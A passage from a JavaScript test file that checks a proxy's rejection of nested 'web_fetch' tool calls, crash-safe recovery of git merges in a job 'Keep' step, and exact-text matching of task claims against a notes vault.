		assert.strictEqual(await post(nj, okMsg({ messages: [{ role: 'user', content: [{ type: 'tool_result', tool_use_id: 't', content: [{ type: 'server_tool_use', name: 'web_fetch' }] }] }] })), 403, 'nested inside a tool result too');
	} finally { await wj.px.close(); await nj.px.close(); await up.close(); }
});

/* ================= 9 Keep is crash-safe ================= */
test('#9 the Keep helper gets clearly more time than the merge; a Keep cut off in the middle is found next time (MERGE_HEAD) and reported, a finished-but-unrecorded one is marked kept, a marker with nothing merged is cleared', async () => {
	assert.ok(HELPER_MS.keep >= 2 * R.MERGE_TIMEOUT_MS && HELPER_MS.keep >= 300000 && HELPER_MS.default >= R.MERGE_TIMEOUT_MS, JSON.stringify(HELPER_MS));
	const home = tmpHome(), proj = makeProject(home);
	// a conflicting-free branch that is merged by hand without committing: what a killed helper leaves
	const { j, wt } = doneJob(home, proj, w => fs.writeFileSync(path.join(w, 'a.txt'), 'a\n'));
	git(proj, 'merge', '--no-ff', '--no-commit', j.branch);
	A.updateJob(home, j.id, { merging: { at: Date.now(), tip: git(proj, 'rev-parse', j.branch) } });
	const h = mkHandler(home);
	const m = await h.model();
	assert.match(m.jobs.find(x => x.id === j.id).halfMerge, /half merged \(MERGE_HEAD\)/);
	const files = await h.message({ type: 'refresh' }); void files;
	await h.message({ type: 'files', id: j.id });
	const k = await h.message({ type: 'keep', id: j.id });
	assert.deepStrictEqual([k.reply.ok, /half merged/.test(k.reply.text)], [false, true], k.reply.text);
	assert.strictEqual(A.readJob(home, j.id).status, 'done'); assert.ok(A.readJob(home, j.id).merging, 'the marker stays until someone looks at the project');
	// the owner aborts: the marker is cleared and Keep works
	git(proj, 'merge', '--abort');
	assert.strictEqual(R.mergeState(home, A.readJob(home, j.id)).state, 'none');
	await h.message({ type: 'refresh' });
	const f2 = await h.message({ type: 'files', id: j.id }); assert.strictEqual(f2.reply.count, 1);
	const k2 = await h.message({ type: 'keep', id: j.id });
	assert.strictEqual(k2.reply.ok, true, k2.reply.text);
	assert.strictEqual(A.readJob(home, j.id).merging, null); assert.strictEqual(A.readJob(home, j.id).status, 'kept');
	h.dispose(); void wt;
	// died after the merge commit, before the record: marked kept, nothing merged twice
	const p2 = makeProject(home, 'p2'), d2 = doneJob(home, p2, w => fs.writeFileSync(path.join(w, 'z.txt'), 'z\n'));
	git(p2, 'merge', '--no-ff', '-m', 'merged', d2.j.branch);
	A.updateJob(home, d2.j.id, { merging: { at: Date.now() } });
	const r = R.keepJob(home, d2.j.id);
	assert.deepStrictEqual([r.ok, A.readJob(home, d2.j.id).status, A.readJob(home, d2.j.id).merging], [true, 'kept', null]);
	assert.strictEqual(git(p2, 'rev-list', '--count', 'HEAD'), '3', 'init + branch commit + one merge commit');
	// a successful Keep writes the marker first and removes it at the end (the marker is there while git runs)
	const p3 = makeProject(home, 'p3'), d3 = doneJob(home, p3, w => fs.writeFileSync(path.join(w, 'y.txt'), 'y\n'));
	const src = fs.readFileSync(path.join(__dirname, '../src/data/awayRun.js'), 'utf8');
	assert.ok(src.indexOf("merging: { at: Date.now(), tip }") < src.indexOf("'merge', '--no-ff'"), 'the marker is written before the merge');
	assert.strictEqual(R.keepJob(home, d3.j.id).ok, true);
});

/* ================= 10 claims need the same task text ================= */
test('#10 recordClaims and the Tasks board match the whole normalised task text, never a part of it', () => {
	const home = tmpHome(), vault = path.join(home, 'vault'); fs.mkdirSync(path.join(vault, 'Today'), { recursive: true });
	fs.writeFileSync(path.join(vault, 'Today', 'Mon.md'), '# Mon\n- [ ] Write the offer for the florist and send it to the printer\n- [ ] Call  Lena   today\n- [ ] Pay\n');
	const j = A.createJob(home, { template: 'keepgoing', blank: '' }, NOW());
	const rep = ['- TASK: Write the offer | FILE: Today/Mon.md | DID: x', '- TASK: Pay | FILE: Today/Mon.md | DID: x', '- TASK: [ ] Call Lena today | FILE: Today/Mon.md | DID: x', '- TASK: Write the offer for the florist and send it | FILE: Today/Mon.md | DID: x'].join('\n');
	const got = R.recordClaims(home, j, rep, vault);
	assert.deepStrictEqual(got.map(c => c.text), ['Pay', 'Call Lena today'], 'a prefix is not the task; spacing and the checkbox do not matter');
	assert.ok(sameTask('- [ ] a  b', 'a b') && !sameTask('a b', 'a') && !sameTask('', ''));
	const board = buildBoard({ vaultDir: vault, claims: [{ vaultFile: 'Today/Mon.md', text: 'Write the offer', jobId: j.id }, { vaultFile: 'Today/Mon.md', text: 'Pay', jobId: j.id }] });
	const flat = [...board.today, ...board.open.flatMap(g => g.tasks)];
	assert.deepStrictEqual(flat.filter(t => t.claimed).map(t => t.text), ['Pay']);
});
